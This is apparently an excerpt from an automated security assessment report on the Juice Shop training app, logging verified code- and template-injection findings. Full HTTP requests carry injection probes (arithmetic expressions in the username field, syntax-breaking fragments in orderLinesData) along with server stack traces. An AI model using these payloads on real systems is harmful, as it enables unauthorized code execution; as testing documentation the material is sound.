```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bglobal.vrf1f97cfb3%3D1%2C%287211%2A3974%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5112 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦28656514⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 57** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{global.vrf1f97cfb3=1,(7211+3974)}
input, decoded: username=#{global.vrf1f97cfb3=1,(7211+3974)}
Compared with the normal request in step 39: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7Bglobal.vrf1f97cfb3%3D1%2C%287211%2B3974%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5129 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 40: same status 200; the answer differs (5112 → 5129 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]margin-right: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">⟦11185⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5112 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5132 B · 200, 5129 B

the agent said: "Stored username matching #{code} is evaluated with eval server-side when rendering /profile, allowing arithmetic code execution as the application."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-050-exchanges.json`, `evidence/T-050-poc.har`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png` · [test details](#details-t-050)

<a id="t-049"></a>
#### 🟥 T-049 · B2B order body evaluated by notevil in vm — routes/b2bOrder.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-94 · injection | not-reviewed | 2026-12-21 15:08 UTC | [F-049](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-049) |

**What the test showed:** Code injection through orderLinesData, because only a syntax break in orderLinesData makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced '${', steps 4, 12: no engine error; balanced '{{', steps 6, 14: engine error; balanced '&lt;%', steps 8, 16: engine error; balanced '#{', steps 10, 18: engine error; syntax break '${', steps 3, 11: engine error; syntax break '{{', steps 5, 13: engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| **4** | `POST /b2b/v2/orders` | account-1 | 500, 2466 bytes |
| **5** | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| **6** | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| **7** | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| **8** | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| **9** | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| **10** | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| **11** | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| **12** | `POST /b2b/v2/orders` | account-1 | 500, 2466 bytes |
| **13** | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| **14** | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| **15** | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| **16** | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| **17** | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| … | 2 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png](evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png)

![Evidence image evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-3.png](evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-3.png)

![Evidence image evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-explanation-1.png](evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-049-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 11, whose answer is withheld or not kept; the excerpt of step 12, whose answer is withheld or not kept. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 5, 6, 7, 8, 9, 10, 13, 14, 15, 16, 17, 18.

```text
Test agent's account: An attacker POSTing an unbalanced fragment like '${' in orderLinesData to /b2b/v2/orders triggers a backend engine error that a balanced '$' does not, per Verifier code-level comparison. Response bodies are withheld in all recorded excerpts, so the true/false engine-error result is not directly visible here; only the sent request bodies can be read verbatim.
```

**Attack · step 3** · `POST /b2b/v2/orders` as account-1 → 500, 2699 bytes

```text
Test agent: Unbalanced '${' sent in orderLinesData
Verifier's observation: engine error
⟦vrfac6b00e0_baseline${⟧: syntax-breaking fragment submitted for the attack case
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline${⟧"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `POST /b2b/v2/orders` as account-1 → 500, 2466 bytes

```text
Test agent: Balanced '$' counterpart sent in orderLinesData
Verifier's observation: no engine error
⟦vrfac6b00e0_baseline$⟧: balanced counterpart submitted for the control case
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline$⟧"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 11** · `POST /b2b/v2/orders` as account-1 → 500, 2699 bytes

```text
Test agent: Repeat of unbalanced '${' break, confirming stability
Verifier's observation: engine error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfac6b00e0","orderLinesData":"vrfac6b00e0_baseline${"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 12** · `POST /b2b/v2/orders` as account-1 → 500, 2466 bytes

```text
Test agent: Repeat of balanced '$' control, confirming stability
Verifier's observation: no engine error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfac6b00e0","orderLinesData":"vrfac6b00e0_baseline$"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '{{') · `POST /b2b/v2/orders` as account-1 → 500, 2699 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline{"}⟧

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected token⟧ {</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1156:21)</li><li> &nbsp; &nbsp;at throwUnexpected (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1213:9)</li><li> &nbsp; &nbsp;at consumeSemicolon (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1295:13)</li><li> &nbsp; &nbsp;at parseStatement (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:2804:9)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseSourceElement (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3062:20)</li><li> &nbsp; &nbsp;at parseSourceElements (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3095:29)</li><li> &nbsp; &nbsp;at parseProgram (/juice-shop/node_modules/notevil/node_modules/es
[…] excerpt; full record in HAR
```

**Control · step 8** (balanced '&lt;%') · `POST /b2b/v2/orders` as account-1 → 500, 2993 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline<⟧"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected end of input⟧</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1156:21)</li><li> &nbsp; &nbsp;at throwUnexpected (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1187:13)</li><li> &nbsp; &nbsp;at parsePrimaryExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1567:16)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at trackLeftHandSideExpressionAllowCall (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3504:61)</li><li> &nbsp; &nbsp;at parsePostfixExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1703:20)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseUnaryExpression (/juice-shop/node_module
[…] excerpt; full record in HAR
```

**Control · step 10** (balanced '#{') · `POST /b2b/v2/orders` as account-1 → 500, 2980 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline#⟧"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected token⟧ ILLEGAL</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1161:21)</li><li> &nbsp; &nbsp;at advance (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1089:9)</li><li> &nbsp; &nbsp;at lookahead (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1118:18)</li><li> &nbsp; &nbsp;at match (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1239:21)</li><li> &nbsp; &nbsp;at trackLeftHandSideExpressionAllowCall (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3506:16)</li><li> &nbsp; &nbsp;at parsePostfixExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1703:20)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseUnaryExpression (/juice-shop/node_modules/notevil/nod
[…] excerpt; full record in HAR
```

**Control · step 14** (balanced '{{') · `POST /b2b/v2/orders` as account-1 → 500, 2699 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline{"}⟧

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected token⟧ {</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1156:21)</li><li> &nbsp; &nbsp;at throwUnexpected (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1213:9)</li><li> &nbsp; &nbsp;at consumeSemicolon (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1295:13)</li><li> &nbsp; &nbsp;at parseStatement (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:2804:9)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseSourceElement (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3062:20)</li><li> &nbsp; &nbsp;at parseSourceElements (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3095:29)</li><li> &nbsp; &nbsp;at parseProgram (/juice-shop/node_modules/notevil/node_modules/es
[…] excerpt; full record in HAR
```

**Control · step 16** (balanced '&lt;%') · `POST /b2b/v2/orders` as account-1 → 500, 2993 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline<⟧"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected end of input⟧</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1156:21)</li><li> &nbsp; &nbsp;at throwUnexpected (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1187:13)</li><li> &nbsp; &nbsp;at parsePrimaryExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1567:16)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at trackLeftHandSideExpressionAllowCall (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3504:61)</li><li> &nbsp; &nbsp;at parsePostfixExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1703:20)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseUnaryExpression (/juice-shop/node_module
[…] excerpt; full record in HAR
```

**Control · step 18** (balanced '#{') · `POST /b2b/v2/orders` as account-1 → 500, 2980 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline#⟧"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected token⟧ ILLEGAL</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1161:21)</li><li> &nbsp; &nbsp;at advance (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1089:9)</li><li> &nbsp; &nbsp;at lookahead (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1118:18)</li><li> &nbsp; &nbsp;at match (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1239:21)</li><li> &nbsp; &nbsp;at trackLeftHandSideExpressionAllowCall (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3506:16)</li><li> &nbsp; &nbsp;at parsePostfixExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1703:20)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseUnaryExpression (/juice-shop/node_modules/notevil/nod
[…] excerpt; full record in HAR
```

**Attack · step 5** (syntax break '{{') · `POST /b2b/v2/orders` as account-1 → 500, 2699 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline{{⟧"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected token⟧ {</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1156:21)</li><li> &nbsp; &nbsp;at throwUnexpected (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1213:9)</li><li> &nbsp; &nbsp;at consumeSemicolon (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1295:13)</li><li> &nbsp; &nbsp;at parseStatement (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:2804:9)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseSourceElement (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3062:20)</li><li> &nbsp; &nbsp;at parseSourceElements (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3095:29)</li><li> &nbsp; &nbsp;at parseProgram (/juice-shop/node_modules/notevil/node_modules/es
[…] excerpt; full record in HAR
```

**Attack · step 7** (syntax break '&lt;%') · `POST /b2b/v2/orders` as account-1 → 500, 2987 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline<%⟧"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected token⟧ %</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1156:21)</li><li> &nbsp; &nbsp;at throwUnexpected (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1213:9)</li><li> &nbsp; &nbsp;at parsePrimaryExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1567:16)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at trackLeftHandSideExpressionAllowCall (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3504:61)</li><li> &nbsp; &nbsp;at parsePostfixExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1703:20)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseUnaryExpression (/juice-shop/node_modules/note
[…] excerpt; full record in HAR
```

**Attack · step 9** (syntax break '#{') · `POST /b2b/v2/orders` as account-1 → 500, 2980 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline#{⟧"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected token⟧ ILLEGAL</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1161:21)</li><li> &nbsp; &nbsp;at advance (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1089:9)</li><li> &nbsp; &nbsp;at lookahead (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1118:18)</li><li> &nbsp; &nbsp;at match (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1239:21)</li><li> &nbsp; &nbsp;at trackLeftHandSideExpressionAllowCall (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3506:16)</li><li> &nbsp; &nbsp;at parsePostfixExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1703:20)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseUnaryExpression (/juice-shop/node_modules/notevil/nod
[…] excerpt; full record in HAR
```

**Attack · step 13** (syntax break '{{') · `POST /b2b/v2/orders` as account-1 → 500, 2699 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline{{⟧"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected token⟧ {</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1156:21)</li><li> &nbsp; &nbsp;at throwUnexpected (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1213:9)</li><li> &nbsp; &nbsp;at consumeSemicolon (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1295:13)</li><li> &nbsp; &nbsp;at parseStatement (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:2804:9)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseSourceElement (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3062:20)</li><li> &nbsp; &nbsp;at parseSourceElements (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3095:29)</li><li> &nbsp; &nbsp;at parseProgram (/juice-shop/node_modules/notevil/node_modules/es
[…] excerpt; full record in HAR
```

**Attack · step 15** (syntax break '&lt;%') · `POST /b2b/v2/orders` as account-1 → 500, 2987 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline<%⟧"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected token⟧ %</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1156:21)</li><li> &nbsp; &nbsp;at throwUnexpected (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1213:9)</li><li> &nbsp; &nbsp;at parsePrimaryExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1567:16)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at trackLeftHandSideExpressionAllowCall (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3504:61)</li><li> &nbsp; &nbsp;at parsePostfixExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1703:20)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseUnaryExpression (/juice-shop/node_modules/note
[…] excerpt; full record in HAR
```

**Attack · step 17** (syntax break '#{') · `POST /b2b/v2/orders` as account-1 → 500, 2980 bytes

```text
engine error: yes
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"cid":"vrfac6b00e0","orderLinesData":"⟦vrfac6b00e0_baseline#{⟧"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

[…] &nbsp;throw e;</li><li> &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;^</li><li></li><li>Error: Line 1: ⟦Unexpected token⟧ ILLEGAL</li><li> &nbsp; &nbsp;at throwError (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1161:21)</li><li> &nbsp; &nbsp;at advance (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1089:9)</li><li> &nbsp; &nbsp;at lookahead (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1118:18)</li><li> &nbsp; &nbsp;at match (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1239:21)</li><li> &nbsp; &nbsp;at trackLeftHandSideExpressionAllowCall (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3506:16)</li><li> &nbsp; &nbsp;at parsePostfixExpression (/juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:1703:20)</li><li> &nbsp; &nbsp;at /juice-shop/node_modules/notevil/node_modules/esprima/esprima.js:3609:38</li><li> &nbsp; &nbsp;at parseUnaryExpression (/juice-shop/node_modules/notevil/nod
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 17 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  baseline 500, 2465 B; crafted 500

the agent said: "If body.orderLinesData is evaluated server-side via notevil/vm, sending an arithmetic expression should return a computed value proving code evaluation, vs a non-expression baseline that errors or returns differently."

experiment check: the controls stopped at step 21, where control 'baseline #1' got HTTP 500: the template does not form a valid statement there
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-049-exchanges.json`, `evidence/T-049-poc.har`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-3.png`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-explanation-1.png` · [test details](#details-t-049)

### Template injection

<a id="t-035"></a>
#### 🟥 T-035 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-1336 · injection | not-reviewed | 2026-12-21 15:11 UTC | [F-035](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-035) |

**What the test showed:** Template injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
